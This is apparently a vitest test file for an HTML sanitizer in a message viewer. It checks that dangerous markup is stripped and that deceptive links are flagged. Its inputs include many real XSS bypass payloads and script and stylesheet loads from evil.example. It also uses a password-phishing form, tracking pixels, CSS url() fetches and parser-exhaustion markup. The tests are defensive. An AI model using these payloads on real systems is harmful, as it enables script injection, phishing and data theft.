// SPDX-License-Identifier: AGPL-3.0-or-later
// The usual ways around a cleaner, one by one. What the browser's own frame stops is beside it (Formatted.tsx); here nothing even arrives.
import { beforeEach, expect, test } from "vitest";
import { build, leadsTo, otherPlace } from "./build";
import { readMarkup } from "./markup";

let doc: Document;
beforeEach(() => {
  // The tests' browser gives a frame no document. So this one stands for it.
  doc = document;
  doc.adoptedStyleSheets = [];
});
const put = (html: string) => {
  const { pictures, links } = build(doc, readMarkup(html));
  return { html: doc.body.innerHTML, pictures, links: [...links.values()] };
};
const sheet = () => Array.from(doc.adoptedStyleSheets[1]?.cssRules ?? [], ({ cssText }) => cssText).join(" ");

test("nothing that could run comes in", () => {
  for (const hostile of [
    "<script>parent.x=1</script>",
    "<ScRiPt src=//evil.example/x.js></sCrIpT >",
    "<script/src=//evil.example/x.js></script>",
    "<scr<script>ipt>x</script>",
    "<img src=x onerror=alert(1)>",
    '<img src="x" ONERROR="alert(1)">',
    "<img/src='x'/onerror=alert(1)>",
    "<svg onload=alert(1)><script>1</script></svg>",
    "<svg><style><img src=x onerror=alert(1)></style></svg>",
    "<math><mtext><table><mglyph><style><!--</style><img title='--&gt;&lt;img src=1 onerror=alert(1)&gt;'></table></math>",
    "<noscript><p title='</noscript><img src=x onerror=alert(1)>'></noscript>",
    "<body onload=alert(1)>",
    "<details open ontoggle=alert(1)>x</details>",
    "<input autofocus onfocus=alert(1)>",
    "<iframe srcdoc='<script>alert(1)</script>'></iframe>",
    "<object data=javascript:alert(1)></object><embed src=javascript:alert(1)>",
    "<template><script>alert(1)</script></template>",
    "<p style=x onclick\n=\nalert(1)>x</p>",
    "<x-thing onclick=alert(1)>x</x-thing>",
    "<!--><img src=x onerror=alert(1)>-->",
    "<textarea></textarea><img src=x onerror=alert(1)>",
    "<base href=//evil.example/><link rel=stylesheet href=//evil.example/x.css><meta http-equiv=refresh content='0;url=//evil.example'>",
  ]) {
    put(hostile);
    for (const one of doc.querySelectorAll("*")) {
      expect(["HTML", "HEAD", "BODY", "IMG", "P", "TABLE"], hostile).toContain(one.tagName);
      for (const { name } of Array.from(one.attributes)) expect(["title", "class"], hostile).toContain(name);
    }
  }
});

test("no form comes in, and what stood in it is text", () => {
  expect(
    put(
      "<form action=https://evil.example/><p>Your password</p><input name=p><button>Go on</button><select><option>x</select></form>",
    ).html,
  ).toBe("<p>Your password</p>Go on");
});

test("a link leads only to the web, to mail or to a telephone, and has no address in the frame", () => {
  for (const hostile of [
    "javascript:alert(1)",
    " java\tscript:alert(1)",
    "&#106;avascript:alert(1)",
    "JaVaScRiPt&colon;alert(1)",
    "\x01javascript:alert(1)",
    "data:text/html,<script>1</script>",
    "vbscript:x",
    "file:///C:/x",
    "blob:https://example.com/1",
    "/patients/912",
    "//evil.example",
    "#top",
    "",
  ])
    expect(put(`<a href="${hostile}">x</a>`).html, hostile).toBe("<a>x</a>");
  // Without one the browser's own menu and dragging offer nothing: the only way is through the question.
  const { links } = put(
    '<a href="https://example.com/a?b=1&copy=2" target=_self rel=opener ping=https://evil.example/p role=button tabindex=-1>Read</a><p role=link tabindex=0>no</p><a xlink:href="https://evil.example/">x</a><map><area href="https://evil.example/"></map><form action="https://evil.example/"><button formaction="https://evil.example/">x</button></form>',
  );
  expect(links).toEqual(["https://example.com/a?b=1&copy=2"]);
  for (const one of doc.body.querySelectorAll("*"))
    for (const name of ["href", "action", "formaction", "xlink:href", "ping", "target", "rel"])
      expect(one.hasAttribute(name), name).toBe(false);
  const all = doc.querySelectorAll<HTMLElement>("[role], [tabindex]");
  expect(Array.from(all, (one) => [one.outerHTML])).toEqual([
    ['<a role="link" tabindex="0" title="https://example.com/a?b=1&amp;copy=2">Read</a>'],
  ]);
  expect(leadsTo("www.example.com/x")?.href).toBe("https://www.example.com/x");
  expect(leadsTo("mailto:ines@example.com")?.href).toBe("mailto:ines@example.com");
});

test("a link whose words name another place says so", () => {
  expect(put("<a href='https://evil.example/in'>www.bank.example</a>").html).toContain("[leads to evil.example]");
  expect(put("<a href='https://bank.example@evil.example/'><b>https://bank.example/login</b></a>").html).toContain(
    "[leads to evil.example]",
  );
  expect(otherPlace("Example.com/help", new URL("https://www.example.com/"))).toBeNull();
  expect(otherPlace("Read more", new URL("https://evil.example/"))).toBeNull();
});

test("no picture has a source of its own; whoever shows them knows which are inside", () => {
  const { html, pictures } = put(
    '<img src="cid:a@b" alt="Logo" width=40 srcset="https://evil.example/2.png 2x"><img src=https://evil.example/p.gif width=1 height=1><img src=//evil.example/q><img src=/app/session><table background=https://evil.example/t.png bgcolor=red></table>',
  );
  expect(html).not.toMatch(/evil|src|session|background/);
  expect(pictures.map(({ kind, source }) => [kind, source])).toEqual([
    ["inside", "cid:a@b"],
    ["web", "https://evil.example/p.gif"],
    ["web", "//evil.example/q"],
  ]);
});

test("styles that fetch, cover or move something are left out, the others stay", () => {
  put(
    "<p style=\"color:red;position:fixed;top:0;background:url(https://evil.example/a);background-color:blue;z-index:9;cursor:url(x),auto;content:'x';animation:a 1s;width:50%\">x</p>",
  );
  const { style } = doc.querySelector("p") as HTMLElement;
  expect(Array.from(style).sort()).toEqual(["background-color", "color", "width"]);
  put(
    `<style>@import "https://evil.example/x.css"; @font-face{font-family:q;src:url(https://evil.example/f)} .a{color:green;background-image:url(https://evil.example/b)}
     @media (max-width: 600px){.b{display:block;position:absolute}} .c{position:fixed} .d{width:expression(alert(1))}</style>
     <style>.e[title^="a"]{font-weight:bold}</style>`,
  );
  expect(sheet()).toMatch(/\.a\s*{\s*color:\s*green;?\s*}/);
  expect(sheet()).toMatch(/@media \(max-width: 600px\)/);
  expect(sheet()).toMatch(/font-weight/);
  expect(sheet()).not.toMatch(/evil|url|import|font-face|position|fixed|expression/);
});

test("broken and endless markup is read all the same", () => {
  expect(put("<table><tr><td>1<td>2<tr><td>3</table>after").html).toBe(
    "<table><tbody><tr><td>1</td><td>2</td></tr><tr><td>3</td></tr></tbody></table>after",
  );
  expect(put("<ul><li>1<li>2</ul><p>a<p>b").html).toBe("<ul><li>1</li><li>2</li></ul><p>a</p><p>b</p>");
  expect(put('5 < 6 &amp; <a href="x').html).toContain("5 &lt; 6 &amp;");
  expect(put("M&uuml;ller &Eacute;").html).toBe("Müller É");
  const began = performance.now();
  expect(readMarkup("<div>".repeat(100_000)).isCut).toBe(true);
  put("<b>".repeat(15_000));
  readMarkup('<a href="'.repeat(100_000));
  readMarkup("<".repeat(300_000));
  expect(performance.now() - began).toBeLessThan(5000);
});
